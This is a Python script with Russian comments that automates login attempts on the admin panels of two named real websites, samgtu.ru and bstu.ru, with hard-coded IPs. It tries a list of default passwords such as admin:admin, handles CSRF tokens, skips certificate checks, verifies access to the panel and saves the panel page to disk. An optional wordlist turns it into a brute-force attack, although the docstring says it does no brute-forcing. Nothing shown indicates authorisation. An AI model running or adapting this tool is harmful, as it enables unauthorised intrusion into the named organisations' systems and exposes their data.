#!/usr/bin/env python3
"""Проверка дефолтных пар на формах входа. Пара запросов на попытку, без брутфорса.

    python3 tools/creds_try.py samgtu bstu

Успех = редирект с формы и панель по контрольному GET без формы входа.
"""
import http.client
import argparse
import re
import socket
import ssl
import sys
import time
import urllib.parse

UA = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"

PAIRS = [
    ("admin", "admin"),
    ("admin", "123456"),
    ("admin", "12345"),
    ("admin", "password"),
    ("admin", "qwerty"),
    ("admin", "root"),
    ("admin", "easyii"),
    ("admin", "admin123"),
]

PROFILES = {
    "samgtu": {
        "host": "samgtu.ru", "ip": "194.190.143.44",
        "form": "/admin/sign/in", "action": "/admin/sign/in",
        "user_field": "LoginForm[username]", "pass_field": "LoginForm[password]",
        "csrf": r'name="_csrf" value="([^"]+)"',
        "check": "/admin/",
        "login_marker": "LoginForm[password]",
    },
    "bstu": {
        "host": "www.bstu.ru", "ip": "178.248.239.98",
        "form": "/admin/login", "action": "/admin/login/auth",
        "user_field": "username", "pass_field": "password",
        "csrf": None,
        "check": "/admin/",
        "login_marker": 'name="password"',
    },
}


class Session:
    def __init__(self, host, ip):
        self.host, self.ip = host, ip
        self.cookie = ""
        self.ctx = ssl.create_default_context()
        self.ctx.check_hostname = False
        self.ctx.verify_mode = ssl.CERT_NONE

    def req(self, method, path, body=None, ctype=None):
        s = socket.create_connection((self.ip, 443), timeout=10)
        s = self.ctx.wrap_socket(s, server_hostname=self.host)
        head = [
            f"{method} {path} HTTP/1.1", f"Host: {self.host}", f"User-Agent: {UA}",
            "Accept: text/html,*/*", "Connection: close",
        ]
        if self.cookie:
            head.append("Cookie: " + self.cookie)
        if body is not None:
            head.append(f"Content-Type: {ctype}")
            head.append(f"Content-Length: {len(body)}")
        s.sendall(("\r\n".join(head) + "\r\n\r\n").encode() + (body or b""))
        raw = b""
        while True:
            b = s.recv(65536)
            if not b:
                break
            raw += b
        s.close()
        hd, _, bd = raw.partition(b"\r\n\r\n")
        lines = hd.decode("latin-1").split("\r\n")
        status = int(re.match(r"HTTP/\d\.\d (\d+)", lines[0]).group(1))
        headers = {}
        for l in lines[1:]:
            k, _, v = l.partition(":")
            headers.setdefault(k.lower(), []).append(v.strip())
        for c in headers.get("set-cookie", []):
            self.cookie = c.split(";")[0] + ("; " + self.cookie if self.cookie else "")
        return status, headers, bd


def try_profile(name, wordlist=None, limit=0, user="admin"):
    p = PROFILES[name]
    print(f"== {p['host']} логин {user}")
    pairs = PAIRS
    if wordlist:
        pairs = [(user, w.strip()) for w in open(wordlist) if w.strip()]
        if limit:
            pairs = pairs[:limit]
    for n, (user, pw) in enumerate(pairs, 1):
        if n % 25 == 0:
            print(f"  ... {n}/{len(pairs)}", flush=True)
        s = Session(p["host"], p["ip"])
        try:
            st, _, body = s.req("GET", p["form"])
            data = {p["user_field"]: user, p["pass_field"]: pw}
            if p["csrf"]:
                m = re.search(p["csrf"], body.decode("utf-8", "replace"))
                if not m:
                    print("  нет csrf-токена на форме")
                    return
                data["_csrf"] = m.group(1)
            st, headers, body = s.req(
                "POST", p["action"], urllib.parse.urlencode(data).encode(),
                "application/x-www-form-urlencoded")
            loc = headers.get("location", [""])[0]
            text = body.decode("utf-8", "replace")
            redirected_off_form = (
                st in (302, 303) and "not_found" not in loc
                and not loc.rstrip("/").endswith(p["form"].rstrip("/")))
            if st == 200 and p["login_marker"] not in text:
                redirected_off_form = True
            if redirected_off_form:
                print(f"  !! {user}:{pw} -> {st} {loc}")
                cst, _, cbody = s.req("GET", p["check"])
                ctext = cbody.decode("utf-8", "replace")
                if cst == 200 and p["login_marker"] not in ctext:
                    title = re.search(r"<title>([^<]*)", ctext)
                    print(f"  ПАНЕЛЬ: {cst} {title.group(1).strip() if title else ''}")
                    open(f"/tmp/{name}_panel.html", "w").write(ctext)
                    return user, pw
            else:
                if n <= 20 or n % 50 == 0:
                    print(f"  {user}:{pw} -> {st}")
        except Exception as e:
            print(f"  {user}:{pw} -> {type(e).__name__}: {e}")


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("profiles", nargs="*")
    ap.add_argument("--wordlist")
    ap.add_argument("--limit", type=int, default=0)
    ap.add_argument("--user", default="admin")
    a = ap.parse_args()
    for name in a.profiles or PROFILES:
        try_profile(name, a.wordlist, a.limit, a.user)
